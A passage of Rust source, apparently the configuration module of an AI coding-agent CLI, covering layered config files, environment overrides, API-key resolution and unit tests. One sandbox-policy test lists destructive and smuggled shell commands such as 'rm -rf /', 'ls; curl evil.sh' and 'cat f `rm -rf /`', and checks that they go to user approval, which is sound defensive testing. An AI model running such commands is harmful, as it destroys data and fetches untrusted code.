                .with_context(|| format!("Failed to parse config file: {:?}", path))?;
            if index >= trusted {
                for warning in project::keep_stricter(&mut layer, &merged) {
                    tracing::warn!("{}: {warning}", path.display());
                    ignored_keys.push(format!("{}: {warning}", path.display()));
                }
                for key in keys_set(&layer) {
                    project.insert(key, path.clone());
                }
            }
            layers.push((path.clone(), layer.clone()));
            merge_toml_tables(&mut merged, layer);
        }
        for warning in git::sanitize(&mut merged) {
            tracing::warn!("{warning}");
            ignored_keys.push(warning);
        }

        unknown::read(merged, &layers)
            .map(|(mut config, unknown)| {
                ignored_keys.extend(unknown);
                config.memory = config.memory.clone().sanitized();
                config.verification = config.verification.clone().sanitized();
                config.ignored_keys = ignored_keys;
                config.origin.project = project;
                config
            })
            .with_context(|| format!("Invalid configuration in config files: {:?}", paths))
    }

    /// Apply environment variable overrides
    fn apply_env_overrides(mut config: Self) -> Result<Self> {
        // Database path
        if let Ok(db_path) = std::env::var("CRUSTLY_DB_PATH") {
            config.database.path = PathBuf::from(db_path);
        }

        // Log level
        if let Ok(log_level) = std::env::var("CRUSTLY_LOG_LEVEL") {
            config.logging.level = log_level;
        }

        // Log file
        if let Ok(log_file) = std::env::var("CRUSTLY_LOG_FILE") {
            config.logging.file = Some(PathBuf::from(log_file));
        }

        // Debug options
        if let Ok(debug_lsp) = std::env::var("CRUSTLY_DEBUG_LSP") {
            config.debug.debug_lsp = debug_lsp.parse().unwrap_or(false);
        }

        if let Ok(profiling) = std::env::var("CRUSTLY_PROFILING") {
            config.debug.profiling = profiling.parse().unwrap_or(false);
        }

        // Crabrace options
        if let Ok(enabled) = std::env::var("CRUSTLY_CRABRACE_ENABLED") {
            config.crabrace.enabled = enabled.parse().unwrap_or(true);
        }

        if let Ok(base_url) = std::env::var("CRUSTLY_CRABRACE_URL") {
            config.crabrace.base_url = base_url;
        }

        if let Ok(auto_update) = std::env::var("CRUSTLY_CRABRACE_AUTO_UPDATE") {
            config.crabrace.auto_update = auto_update.parse().unwrap_or(true);
        }

        // Provider API keys from environment
        Self::load_provider_api_keys(&mut config)?;

        Ok(config)
    }

    /// Resolve the key of every built-in provider that takes one, by
    /// ADR 0008: environment variable, then OS keyring entry, then `api_key`
    /// from the config files. A key found in the environment or the keyring
    /// enables a provider that has no config section, as an environment
    /// variable always did; a section with `enabled = false` stays disabled.
    /// Where each key came from is kept in `providers.key_sources`.
    pub fn resolve_provider_api_keys(config: &mut Self, lookup: &dyn credentials::KeyLookup) {
        let providers = &mut config.providers;
        for spec in credentials::builtin_specs() {
            let current = match spec.provider.as_str() {
                "qwen" => providers.qwen.as_ref().and_then(|p| p.api_key.clone()),
                name => providers
                    .builtin_section(name)
                    .and_then(|p| p.as_ref())
                    .and_then(|p| p.api_key.clone()),
            };
            let Some(key) = credentials::resolve(&spec, current.as_deref(), lookup) else {
                continue;
            };
            // Skip a value that is already the resolved key (a second
            // resolution of the same config): it is not the file's own key.
            if spec.provider == "openai"
                && key.source != credentials::KeySource::ConfigFile
                && current.as_deref().map(str::trim) != Some(key.expose())
            {
                providers.openai_config_file_key = current
                    .filter(|k| !k.trim().is_empty())
                    .map(|k| k.trim().to_string());
            }
            providers
                .key_sources
                .insert(spec.provider.clone(), key.provenance());
            let value = Some(key.into_value());
            match spec.provider.as_str() {
                "qwen" => {
                    providers
                        .qwen
                        .get_or_insert_with(QwenProviderConfig::default)
                        .api_key = value
                }
                name => {
                    if let Some(section) = providers.builtin_section(name) {
                        section
                            .get_or_insert_with(ProviderConfig::enabled_empty)
                            .api_key = value;
                    }
                }
            }
        }
        for (name, endpoint) in &providers.openai_compatible {
            let key = endpoint.enabled.then(|| {
                crate::llm::provider::openai_compatible::resolve_api_key(name, endpoint, lookup)
            });
            if let Some(key) = key.flatten() {
                providers.key_sources.insert(name.clone(), key.provenance());
            }
        }
    }

    /// Load provider API keys (environment, then OS keyring, then config
    /// file: [`credentials`]) and the provider settings read from
    /// environment variables.
    fn load_provider_api_keys(config: &mut Self) -> Result<()> {
        Self::resolve_provider_api_keys(config, &credentials::SystemLookup);

        // OpenAI base URL (for LM Studio, Ollama, etc.)
        if let Ok(base_url) = std::env::var("OPENAI_BASE_URL") {
            let provider = config.providers.openai.get_or_insert(ProviderConfig {
                enabled: true,
                api_key: None,
                base_url: None,
                default_model: None,
                images: Default::default(),
            });
            provider.base_url = Some(base_url);
        }

        // AWS credentials are typically loaded via AWS SDK default chain
        // Azure uses AZURE_OPENAI_KEY and AZURE_OPENAI_ENDPOINT

        if let Ok(endpoint) = std::env::var("AZURE_OPENAI_ENDPOINT") {
            let provider = config.providers.azure.get_or_insert(ProviderConfig {
                enabled: true,
                api_key: None,
                base_url: None,
                default_model: None,
                images: Default::default(),
            });
            provider.base_url = Some(endpoint);
        }

        // Qwen base URL (for vLLM, LM Studio, etc.)
        if let Ok(base_url) = std::env::var("QWEN_BASE_URL") {
            let provider = config.providers.qwen.get_or_insert(QwenProviderConfig {
                enabled: true,
                api_key: None,
                base_url: None,
                default_model: None,
                tool_parser: None,
                enable_thinking: false,
                thinking_budget: None,
                region: None,
                top_p: None,
                top_k: None,
                repetition_penalty: None,
                images: Default::default(),
            });
            provider.base_url = Some(base_url);
        }

        // Qwen thinking mode
        if let Ok(thinking) = std::env::var("QWEN_ENABLE_THINKING") {
            let provider = config.providers.qwen.get_or_insert(QwenProviderConfig {
                enabled: true,
                api_key: None,
                base_url: None,
                default_model: None,
                tool_parser: None,
                enable_thinking: false,
                thinking_budget: None,
                region: None,
                top_p: None,
                top_k: None,
                repetition_penalty: None,
                images: Default::default(),
            });
            provider.enable_thinking = thinking.parse().unwrap_or(false);
        }

        // Ollama native provider (distinct from OPENAI_BASE_URL pointed at
        // Ollama's OpenAI-compatible shim). OLLAMA_HOST matches the official
        // Ollama CLI's own env var convention.
        if let Ok(host) = std::env::var("OLLAMA_HOST").or_else(|_| std::env::var("OLLAMA_BASE_URL"))
        {
            let provider = config
                .providers
                .ollama
                .get_or_insert_with(OllamaProviderConfig::default);
            provider.host = host;
        }
        // Every reader of `host` needs a full URL. One that cannot be read
        // stays as it is, for `validate` to refuse.
        if let Some(ollama) = &mut config.providers.ollama {
            if let Some(url) = ollama_host_url(&ollama.host) {
                ollama.host = url;
            }
        }

        if let Ok(model) = std::env::var("OLLAMA_MODEL") {
            let provider = config
                .providers
                .ollama
                .get_or_insert_with(OllamaProviderConfig::default);
            provider.default_model = Some(model);
        }

        Ok(())
    }

    /// Validate configuration
    pub fn validate(&self) -> Result<()> {
        tracing::debug!("Validating configuration...");

        // Validate database path parent directory exists
        if let Some(parent) = self.database.path.parent() {
            if !parent.exists() {
                tracing::warn!(
                    "Database parent directory does not exist, will be created: {:?}",
                    parent
                );
            }
        }

        // Validate log level
        let valid_levels = ["trace", "debug", "info", "warn", "error"];
        if !valid_levels.contains(&self.logging.level.as_str()) {
            anyhow::bail!(
                "Invalid log level: {}. Must be one of: {:?}",
                self.logging.level,
                valid_levels
            );
        }

        // Validate Crabrace URL if enabled
        if self.crabrace.enabled && self.crabrace.base_url.is_empty() {
            anyhow::bail!("Crabrace is enabled but base_url is empty");
        }

        for (name, instance) in &self.providers.openai_compatible {
            instance.validate(name).map_err(|e| anyhow::anyhow!(e))?;
        }

        // Falling back to the default server would answer "model not found".
        if let Some(ollama) = self.providers.ollama.as_ref().filter(|o| o.enabled) {
            if ollama_host_url(&ollama.host).is_none() {
                anyhow::bail!(
                    "Invalid Ollama address: {:?}. Set OLLAMA_HOST, or host under \
                     [providers.ollama], to an address such as http://127.0.0.1:11434",
                    ollama.host
                );
            }
        }

        tracing::debug!("Configuration validation passed");
        Ok(())
    }

    /// Save configuration to a file
    pub fn save(&self, path: &Path) -> Result<()> {
        let toml_string =
            toml::to_string_pretty(self).context("Failed to serialize config to TOML")?;

        // Create parent directory if it doesn't exist
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent)
                .with_context(|| format!("Failed to create config directory: {:?}", parent))?;
        }

        fs::write(path, toml_string)
            .with_context(|| format!("Failed to write config file: {:?}", path))?;

        tracing::info!("Configuration saved to: {:?}", path);
        Ok(())
    }
}

/// `[memory.lifecycle]`: how long episodes are kept (section 13.4).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MemoryLifecycleConfig {
    /// Episodes older than this many days are archived by consolidation.
    #[serde(default = "default_episode_retention_days")]
    pub episode_retention_days: i64,
}

impl Default for MemoryLifecycleConfig {
    fn default() -> Self {
        Self {
            episode_retention_days: default_episode_retention_days(),
        }
    }
}

fn default_episode_retention_days() -> i64 {
    180
}

#[cfg(test)]
mod tests {
    #[test]
    fn the_shell_follows_the_system_unless_it_is_chosen() {
        let shell = |text: &str| {
            let tools = toml::from_str::<crate::config::ToolsConfig>(text).unwrap();
            tools.shell.is_powershell()
        };
        assert_eq!(shell(""), cfg!(windows));
        assert_eq!(shell("shell = \"auto\""), cfg!(windows));
        assert!(shell("shell = \"powershell\""));
        assert!(!shell("shell = \"bash\""));
    }

    #[test]
    fn agent_limits_on_silent_rounds_and_replies_are_read() {
        let agent = |text: &str| toml::from_str::<crate::config::AgentConfig>(text).unwrap();

        let unset = agent("");
        assert_eq!(unset.max_silent_rounds(Some(6)), Some(6), "the chat");
        assert_eq!(unset.max_silent_rounds(None), None, "crustly run");
        assert_eq!(unset.reply_limits(), Default::default());

        let set = agent(
            "max_silent_rounds = 12\nmax_reply_tokens = 8192\n\
         [model_reply_tokens]\n\"ornith-1.5:9b\" = 16384",
        );
        assert_eq!(set.max_silent_rounds(Some(6)), Some(12));
        assert_eq!(set.max_silent_rounds(None), Some(12));
        assert_eq!(set.reply_limits().for_model("ornith-1.5:9b", true), 16_384);
        assert_eq!(set.reply_limits().for_model("other", true), 8192);

        assert_eq!(
            agent("max_silent_rounds = 0").max_silent_rounds(Some(6)),
            None,
            "0 removes the limit"
        );
        let written = toml::to_string(&set).unwrap();
        assert_eq!(agent(&written).reply_limits(), set.reply_limits());
    }

    // ── API key resolution (ADR 0008) ──────────────────────────────────────

    mod key_resolution {
        use super::super::credentials::tests::{capture_logs, FakeLookup};
        use super::super::credentials::{builtin_specs, KeySource};
        use super::super::Config;

        fn key(tag: &str) -> String {
            format!("{}-{}-{}", "test", tag, "fedcba9876543210")
        }

        fn parse(toml: &str) -> Config {
            toml::from_str(toml).unwrap()
        }

        fn api_key(config: &Config, provider: &str) -> Option<String> {
            let p = &config.providers;
            match provider {
                "anthropic" => p.anthropic.as_ref().and_then(|c| c.api_key.clone()),
                "openai" => p.openai.as_ref().and_then(|c| c.api_key.clone()),
                "gemini" => p.gemini.as_ref().and_then(|c| c.api_key.clone()),
                "azure" => p.azure.as_ref().and_then(|c| c.api_key.clone()),
                "qwen" => p.qwen.as_ref().and_then(|c| c.api_key.clone()),
                other => panic!("unknown provider {other}"),
            }
        }

        /// Every built-in provider, every combination of the three sources.
        #[test]
        fn every_builtin_provider_follows_the_same_precedence() {
            for spec in builtin_specs() {
                let name = spec.provider.as_str();
                let env_var = spec.env_vars[0].as_str();
                for mask in 0..8u8 {
                    let (env, keyring, file) = (mask & 4 != 0, mask & 2 != 0, mask & 1 != 0);
                    let mut config = if file {
                        parse(&format!(
                            "[providers.{name}]\napi_key = \"{}\"\n",
                            key("file")
                        ))
                    } else {
                        Config::default()
                    };
                    let mut lookup = FakeLookup::default();
                    if env {
                        lookup = lookup.with_env(env_var, &key("env"));
                    }
                    if keyring {
                        lookup = lookup.with_keyring(&spec.keyring_entry, &key("keyring"));
                    }
                    Config::resolve_provider_api_keys(&mut config, &lookup);

                    let expected = if env {
                        Some(("env", KeySource::Environment))
                    } else if keyring {
                        Some(("keyring", KeySource::Keyring))
                    } else if file {
                        Some(("file", KeySource::ConfigFile))
                    } else {
                        None
                    };
                    let case = format!("{name}: env={env} keyring={keyring} file={file}");
                    assert_eq!(
                        api_key(&config, name),
                        expected.map(|(t, _)| key(t)),
                        "{case}"
                    );
                    assert_eq!(
                        config.providers.key_sources.get(name).map(|p| p.source),
                        expected.map(|(_, s)| s),
                        "{case}"
                    );
                }
            }
        }

        /// A key stored with `crustly keyring set` makes the provider usable
        /// with no config section, as an environment variable always did.
        #[test]
        fn a_keyring_key_enables_a_provider_without_a_section() {
            let mut config = Config::default();
            let lookup = FakeLookup::default().with_keyring("anthropic_api_key", &key("keyring"));
            Config::resolve_provider_api_keys(&mut config, &lookup);
            let anthropic = config.providers.anthropic.as_ref().unwrap();
            assert!(anthropic.enabled);
            assert_eq!(anthropic.api_key, Some(key("keyring")));
            assert_eq!(
                config.providers.key_sources["anthropic"].describe(),
                "OS keyring entry anthropic_api_key"
            );
            assert!(config.providers.openai.is_none());
        }

        #[test]
        fn a_disabled_section_stays_disabled() {
            let mut config = parse("[providers.openai]\nenabled = false\n");
            let lookup = FakeLookup::default().with_keyring("openai_api_key", &key("keyring"));
            Config::resolve_provider_api_keys(&mut config, &lookup);
            let openai = config.providers.openai.as_ref().unwrap();
            assert!(!openai.enabled);
            assert_eq!(openai.api_key, Some(key("keyring")));
        }

        /// An environment key takes precedence, but the file's own OpenAI
        /// key is kept for a custom `base_url` that must not get the other.
        #[test]
        fn the_openai_config_file_key_is_kept_behind_an_env_key() {
            let mut config = parse(&format!(
                "[providers.openai]\napi_key = \"{}\"\nbase_url = \"http://192.168.1.20:1234/v1\"\n",
                key("file")
            ));
            let lookup = FakeLookup::default().with_env("OPENAI_API_KEY", &key("env"));
            Config::resolve_provider_api_keys(&mut config, &lookup);
            assert_eq!(api_key(&config, "openai"), Some(key("env")));
            assert_eq!(config.providers.openai_config_file_key, Some(key("file")));
            // Resolving again does not take the env key for the file's.
            Config::resolve_provider_api_keys(&mut config, &lookup);
            assert_eq!(config.providers.openai_config_file_key, Some(key("file")));

            let mut config = parse(&format!(
                "[providers.openai]\napi_key = \"{}\"\n",
                key("file")
            ));
            Config::resolve_provider_api_keys(&mut config, &FakeLookup::default());
            assert_eq!(config.providers.openai_config_file_key, None);
        }

        /// No key anywhere: nothing is created; a blank `api_key` in the file
        /// is left as written; blank env and keyring values are skipped.
        #[test]
        fn missing_and_blank_keys() {
            let mut config = Config::default();
            Config::resolve_provider_api_keys(&mut config, &FakeLookup::default());
            assert!(config.providers.anthropic.is_none());
            assert!(config.providers.qwen.is_none());
            assert!(config.providers.key_sources.is_empty());

            let mut config = parse("[providers.gemini]\napi_key = \"\"\n");
            let lookup = FakeLookup::default()
                .with_env("GEMINI_API_KEY", "")
                .with_keyring("gemini_api_key", "  ");
            Config::resolve_provider_api_keys(&mut config, &lookup);
            assert_eq!(api_key(&config, "gemini").as_deref(), Some(""));
            assert!(config.providers.key_sources.is_empty());

            let lookup = FakeLookup::default()
                .with_env("GEMINI_API_KEY", "")
                .with_keyring("gemini_api_key", &key("keyring"));
            Config::resolve_provider_api_keys(&mut config, &lookup);
            assert_eq!(api_key(&config, "gemini"), Some(key("keyring")));
        }

        /// The resolved key is never serialized with the provenance, and no
        /// log line carries a key.
        #[test]
        fn keys_never_reach_logs_or_provenance() {
            let lookup = FakeLookup::default()
                .with_env("OPENAI_API_KEY", &key("env"))
                .with_keyring("anthropic_api_key", &key("keyring"));
            let mut config = parse(&format!(
                "[providers.anthropic]\napi_key = \"{}\"\n[providers.gemini]\napi_key = \"{}\"\n",
                key("file"),
                key("file2")
            ));
            let logs = capture_logs(|| Config::resolve_provider_api_keys(&mut config, &lookup));
            let provenance = format!("{:?}", config.providers.key_sources);
            for tag in ["env", "keyring", "file", "file2"] {
                assert!(!logs.contains(&key(tag)), "key in logs: {logs}");
                assert!(!provenance.contains(&key(tag)), "key in provenance");
            }
            assert!(logs.contains("takes precedence over api_key"), "{logs}");
        }
    }

    use super::*;
    use tempfile::NamedTempFile;

    /// `--model` must land on the provider `create_provider` will actually select.
    /// If it set the model on a *different* provider, the override would silently
    /// do nothing while the CLI reported success - the user would believe they were
    /// testing one model while running another.
    #[test]
    fn model_override_targets_the_selected_provider() {
        // Ollama enabled, no Qwen: Ollama is selected, so Ollama takes the model.
        let mut providers = ProviderConfigs {
            ollama: Some(OllamaProviderConfig {
                enabled: true,
                default_model: Some("ornith:9b".to_string()),
                ..Default::default()
            }),
            ..Default::default()
        };
        assert_eq!(
            providers
                .override_default_model("qwen2.5-coder:7b")
                .as_deref(),
            Some("ollama")
        );
        assert_eq!(
            providers.ollama.as_ref().unwrap().default_model.as_deref(),
            Some("qwen2.5-coder:7b"),
        );
    }

    /// Qwen outranks Ollama in `create_provider`, so it must outrank it here too.
    #[test]
    fn model_override_respects_provider_precedence() {
        let mut providers = ProviderConfigs {
            qwen: Some(QwenProviderConfig {
                base_url: Some("http://localhost:8000/v1".to_string()),
                ..Default::default()
            }),
            ollama: Some(OllamaProviderConfig {
                enabled: true,
                default_model: Some("ornith:9b".to_string()),
                ..Default::default()
            }),
            ..Default::default()
        };
        assert_eq!(
            providers.override_default_model("qwen3-8b").as_deref(),
            Some("qwen")
        );
        assert_eq!(
            providers.qwen.as_ref().unwrap().default_model.as_deref(),
            Some("qwen3-8b"),
        );
        // Ollama is not the selected provider, so it must be left alone.
        assert_eq!(
            providers.ollama.as_ref().unwrap().default_model.as_deref(),
            Some("ornith:9b"),
            "override must not touch a provider that will not be selected",
        );
    }

    /// A disabled Ollama is not selected, so it must not silently swallow the
    /// override - the CLI needs the `None` to report a real error.
    #[test]
    fn model_override_reports_when_no_provider_can_take_it() {
        let mut providers = ProviderConfigs {
            ollama: Some(OllamaProviderConfig {
                enabled: false,
                ..Default::default()
            }),
            ..Default::default()
        };
        assert_eq!(
            providers
                .override_default_model("qwen2.5-coder:7b")
                .as_deref(),
            None
        );
        assert!(providers.ollama.as_ref().unwrap().default_model.is_none());
    }

    /// The override must skip a disabled provider for the same reason
    /// `create_provider` does - otherwise `--model` would set the model on a
    /// provider that never runs and report success.
    #[test]
    fn model_override_skips_disabled_providers() {
        let mut providers = ProviderConfigs {
            // Disabled, but has a base_url - the exact shape that used to be
            // selected anyway.
            qwen: Some(QwenProviderConfig {
                enabled: false,
                base_url: Some("http://localhost:8000/v1".to_string()),
                ..Default::default()
            }),
            ollama: Some(OllamaProviderConfig {
                enabled: true,
                ..Default::default()
            }),
            ..Default::default()
        };

        assert_eq!(
            providers
                .override_default_model("qwen2.5-coder:7b")
                .as_deref(),
            Some("ollama"),
            "the disabled Qwen must be skipped, so Ollama takes the override",
        );
        assert!(
            providers.qwen.as_ref().unwrap().default_model.is_none(),
            "a disabled provider must not receive the override",
        );
    }

    /// Gemini sits between OpenAI and Anthropic in `create_provider`'s chain,
    /// and requires an api_key (not just `enabled`) to be selected - the
    /// override predicate must match both conditions exactly.
    #[test]
    fn model_override_targets_gemini_when_it_is_the_selected_provider() {
        let mut providers = ProviderConfigs {
            gemini: Some(ProviderConfig {
                enabled: true,
                api_key: Some("test-key".to_string()),
                base_url: None,
                default_model: None,
                images: Default::default(),
            }),
            anthropic: Some(ProviderConfig {
                enabled: true,
                api_key: Some("anthropic-key".to_string()),
                base_url: None,
                default_model: None,
                images: Default::default(),
            }),
            ..Default::default()
        };

        assert_eq!(
            providers
                .override_default_model("gemma-4-31b-it")
                .as_deref(),
            Some("gemini")
        );
        assert_eq!(
            providers.gemini.as_ref().unwrap().default_model.as_deref(),
            Some("gemma-4-31b-it"),
        );
        assert!(
            providers
                .anthropic
                .as_ref()
                .unwrap()
                .default_model
                .is_none(),
            "override must not touch a provider that will not be selected",
        );
    }

    /// A Gemini section without an api_key is not a runnable provider, so the
    /// override must fall through to Anthropic, mirroring `try_create_gemini`.
    #[test]
    fn model_override_skips_gemini_without_api_key() {
        let mut providers = ProviderConfigs {
            gemini: Some(ProviderConfig {
                enabled: true,
                api_key: None,
                base_url: None,
                default_model: None,
                images: Default::default(),
            }),
            anthropic: Some(ProviderConfig {
                enabled: true,
                api_key: Some("anthropic-key".to_string()),
                base_url: None,
                default_model: None,
                images: Default::default(),
            }),
            ..Default::default()
        };

        assert_eq!(
            providers
                .override_default_model("claude-3-5-sonnet-20240620")
                .as_deref(),
            Some("anthropic")
        );
        assert!(providers.gemini.as_ref().unwrap().default_model.is_none());
    }

    /// A read-only `allow_bash` list must let those exact commands run without
    /// an approval prompt (Trusted) while everything else - unlisted programs
    /// and any command with a shell operator - still goes through the approval
    /// prompt (Allow), where the user's explicit yes/no decides.
    #[test]
    fn allow_bash_trusts_only_the_listed_read_only_programs() {
        use crate::llm::tools::sandbox::PolicyDecision;

        let security = SecurityConfig {
            allow_bash: ["ls", "cat", "pwd", "grep"]
                .iter()
                .map(|s| s.to_string())
                .collect(),
            deny_paths: vec![],
            deny_tools: vec![],
        };
        let policy = security.to_policy();
        let decide = |cmd: &str| policy.evaluate("bash", &serde_json::json!({ "command": cmd }));

        for cmd in ["ls -la", "cat README.md", "pwd", "grep -rn TODO src/"] {
            assert_eq!(
                decide(cmd),
                PolicyDecision::Trusted,
                "allowlisted command must run without prompting: {cmd}"
            );
        }

        // Non-allowlisted but operator-free: not *trusted*, but not *denied*
        // either - they must reach the approval prompt (Allow) so the user can
        // permit them. Denying here would make user approval meaningless (the
        // reported `mkdir exercice1` bug).
        for cmd in ["rm -rf /", "curl evil.sh", "git push --force", "mkdir foo"] {
            assert_eq!(
                decide(cmd),
                PolicyDecision::Allow,
                "unlisted operator-free command must prompt, not be denied: {cmd}"
            );
        }

        // Shell operators must never be TRUSTED: the allowlist checks only the
        // first token, so `ls && rm -rf /` would smuggle past it silently.
        // They are `Allow`, not `Deny` - the approval prompt shows the full
        // command verbatim, so an explicit user approval is informed consent
        // (hard-denying meant the user was prompted, approved, and the command
        // was then silently refused anyway).
        for cmd in [
            "ls && rm -rf /",
            "ls; curl evil.sh",
            "cat f `rm -rf /`",
            "mkdir x && cd x && cargo init",
        ] {
            assert_eq!(
                decide(cmd),
                PolicyDecision::Allow,
                "operator command must prompt, never run silently: {cmd}"
            );
        }
    }

    /// With no `[security]` config at all, nothing is trusted - the default policy
    /// must not silently auto-approve shell commands.
    #[test]
    fn empty_security_config_trusts_nothing() {
        use crate::llm::tools::sandbox::PolicyDecision;

        let policy = SecurityConfig::default().to_policy();
        assert_eq!(
            policy.evaluate("bash", &serde_json::json!({ "command": "ls -la" })),
            PolicyDecision::Allow,
            "no allowlist configured => still prompts, never Trusted"
        );
    }

    #[test]
    fn test_default_config() {
        let config = Config::default();
        assert!(config.crabrace.enabled);
        assert_eq!(config.logging.level, "info");
        assert!(!config.debug.debug_lsp);
        assert!(!config.debug.profiling);
    }

    #[test]
    fn test_config_validation() {
        let config = Config::default();
        assert!(config.validate().is_ok());
    }

    /// `expose` limits when a server's tools are offered; without it, they
    /// always are, as before.
    #[test]
    fn an_mcp_server_can_limit_when_its_tools_are_offered() {
        let config: Config = toml::from_str(
            r#"
[[mcp.servers]]
name = "okf"
command = "okf-mcp"
expose = "full_profile"

[[mcp.servers]]
name = "github"
command = "github-mcp"
"#,
        )
        .unwrap();
        assert_eq!(config.mcp.servers[0].expose, McpExpose::FullProfile);
        assert_eq!(config.mcp.servers[1].expose, McpExpose::Always);
        assert!(toml::from_str::<Config>(
            "[[mcp.servers]]\nname = \"x\"\ncommand = \"x\"\nexpose = \"sometimes\"\n"
        )
        .is_err());
    }

    #[test]
    fn test_config_validation_invalid_log_level() {
        let mut config = Config::default();
        config.logging.level = "invalid".to_string();
        assert!(config.validate().is_err());
    }

    #[test]
    fn test_config_validation_empty_crabrace_url() {
        let mut config = Config::default();
        config.crabrace.base_url = String::new();
        assert!(config.validate().is_err());
    }

    #[test]
    fn test_config_from_toml() {
        let toml_content = r#"
[database]
path = "/custom/path/db.sqlite"

[logging]
level = "debug"

[debug]
debug_lsp = true
profiling = true

[crabrace]
enabled = false
        "#;

        let config: Config = toml::from_str(toml_content).unwrap();
        assert_eq!(
            config.database.path,
            PathBuf::from("/custom/path/db.sqlite")
        );
        assert_eq!(config.logging.level, "debug");
        assert!(config.debug.debug_lsp);
        assert!(config.debug.profiling);
        assert!(!config.crabrace.enabled);
    }

    #[test]
    fn test_config_save_and_load() {
        let temp_file = NamedTempFile::new().unwrap();
        let config = Config::default();

        // Save config
        config.save(temp_file.path()).unwrap();

        // Load config back
        let contents = std::fs::read_to_string(temp_file.path()).unwrap();
        let loaded_config: Config = toml::from_str(&contents).unwrap();

        assert_eq!(loaded_config.logging.level, config.logging.level);
        assert_eq!(loaded_config.crabrace.enabled, config.crabrace.enabled);
    }

    /// Write `contents` to a temp file. The caller keeps the handle alive.
    fn config_file(contents: &str) -> NamedTempFile {
        let file = NamedTempFile::new().unwrap();
        std::fs::write(file.path(), contents).unwrap();
        file
    }

    fn layers(files: &[&NamedTempFile]) -> Vec<PathBuf> {
        files.iter().map(|f| f.path().to_path_buf()).collect()
    }

    #[test]
    fn test_from_layers_keeps_keys_the_later_file_does_not_set() {
        let system =
            config_file("[logging]\nlevel = \"debug\"\n\n[database]\npath = \"system.db\"\n");
        let project = config_file("[logging]\nfile = \"project.log\"\n");

        let config = Config::from_layers(&layers(&[&system, &project])).unwrap();

        // Set only by the system file.
        assert_eq!(config.logging.level, "debug");
        assert_eq!(config.database.path, PathBuf::from("system.db"));
        // Set by the project file.
        assert_eq!(config.logging.file, Some(PathBuf::from("project.log")));
    }

    #[test]
    fn test_from_layers_later_file_wins_on_the_same_key() {
        let system = config_file("[logging]\nlevel = \"debug\"\n");
        let local = config_file("[logging]\nlevel = \"warn\"\n");

        let config = Config::from_layers(&layers(&[&system, &local])).unwrap();

        assert_eq!(config.logging.level, "warn");
    }

    #[test]
    fn test_from_layers_merges_nested_tables() {
        let system = config_file(
            "[providers.openai]\nenabled = true\nbase_url = \"http://localhost:1234/v1\"\n",
        );
        let project = config_file("[providers.openai]\ndefault_model = \"qwen3.5:9b\"\n");

        let config = Config::from_layers(&layers(&[&system, &project])).unwrap();

        let openai = config.providers.openai.expect("openai provider configured");
        assert!(openai.enabled);
        assert_eq!(openai.base_url.as_deref(), Some("http://localhost:1234/v1"));
        assert_eq!(openai.default_model.as_deref(), Some("qwen3.5:9b"));
    }

    #[test]
    fn test_from_layers_replaces_arrays_instead_of_concatenating() {
        let system = config_file(
            "[security]\ndeny_tools = [\"bash\", \"powershell\"]\ndeny_paths = [\"/etc\"]\n",
        );
        let project = config_file("[security]\ndeny_tools = [\"execute_code\"]\n");

        let config = Config::from_layers(&layers(&[&system, &project])).unwrap();

        assert_eq!(config.security.deny_tools, vec!["execute_code".to_string()]);
        // Not set by the project file, so kept from the system file.
        assert_eq!(config.security.deny_paths, vec!["/etc".to_string()]);
    }

    #[test]
    fn at_50_the_interface_is_the_users_and_other_files_are_remembered() {
        let dir = tempfile::tempdir().unwrap();
        let file = |name: &str, text: &str| {
            let path = dir.path().join(name);
            std::fs::write(&path, text).unwrap();
            path
        };
        let mine = file("mine.toml", "[ui]\ntheme = \"light\"\n");
        let theirs = file(
            "theirs.toml",
            "[ui]\ntheme = \"dark\"\nmouse = true\n[memory]\nlong_term = false\n",
        );
        let config = Config::from_trusted_layers(&[mine, theirs.clone()], 1).unwrap();
        assert_eq!(config.ui.theme, UiTheme::Light);
        assert!(!config.ui.mouse);
        assert_eq!(config.ignored_keys.len(), 1, "{:?}", config.ignored_keys);
        let origin = &config.origin;
        assert_eq!(origin.of("memory", "long_term"), Some(theirs.as_path()));
        assert_eq!(origin.of("ui", "theme"), None);

        let config = Config::load_from_path(&theirs).unwrap();
        assert!(config.ui.mouse, "a file named by the user is theirs");
        assert_eq!(config.origin.of("ui", "ascii"), Some(theirs.as_path()));
    }

    #[test]
    fn test_from_layers_without_files_is_default() {
        let config = Config::from_layers(&[]).unwrap();
        let default = Config::default();

        assert_eq!(config.logging.level, default.logging.level);
        assert_eq!(config.database.path, default.database.path);
        assert_eq!(config.crabrace.enabled, default.crabrace.enabled);
    }

    #[test]
    fn test_from_layers_reports_the_files_on_an_invalid_value() {
        let system = config_file("[logging]\nlevel = \"debug\"\n");
        let local = config_file("[logging]\nlevel = 5\n");

        let err = Config::from_layers(&layers(&[&system, &local])).unwrap_err();

        let message = format!("{:#}", err);
        assert!(
            message.contains(&format!("{:?}", local.path())),
            "{message}"
        );
    }

    #[test]
    fn test_from_layers_reports_the_file_with_a_syntax_error() {
        let system = config_file("[logging]\nlevel = \"debug\"\n");
        let broken = config_file("[logging\nlevel = \"warn\"\n");

        let err = Config::from_layers(&layers(&[&system, &broken])).unwrap_err();

        let message = format!("{:#}", err);
        assert!(message.contains("Failed to parse config file"), "{message}");
        assert!(
            message.contains(&format!("{:?}", broken.path())),
            "{message}"
        );
    }

    #[test]
    fn test_config_env_overrides() {
        // Set environment variables
        std::env::set_var("CRUSTLY_LOG_LEVEL", "trace");
        std::env::set_var("CRUSTLY_DEBUG_LSP", "true");
        std::env::set_var("CRUSTLY_PROFILING", "true");
        std::env::set_var("CRUSTLY_DB_PATH", "/tmp/test.db");

        let config = Config::default();
        let config_with_env = Config::apply_env_overrides(config).unwrap();

        assert_eq!(config_with_env.logging.level, "trace");
        assert!(config_with_env.debug.debug_lsp);
        assert!(config_with_env.debug.profiling);
        assert_eq!(config_with_env.database.path, PathBuf::from("/tmp/test.db"));

        // Clean up
        std::env::remove_var("CRUSTLY_LOG_LEVEL");
        std::env::remove_var("CRUSTLY_DEBUG_LSP");
        std::env::remove_var("CRUSTLY_PROFILING");
        std::env::remove_var("CRUSTLY_DB_PATH");
    }

    #[test]
    fn test_provider_config_api_keys_from_env() {
        // Set environment variables
        std::env::set_var("ANTHROPIC_API_KEY", "test-anthropic-key");
        std::env::set_var("OPENAI_API_KEY", "test-openai-key");

        let config = Config::default();
        let config_with_env = Config::apply_env_overrides(config).unwrap();

        assert!(config_with_env.providers.anthropic.is_some());
        assert_eq!(
            config_with_env
                .providers
                .anthropic
                .as_ref()
                .unwrap()
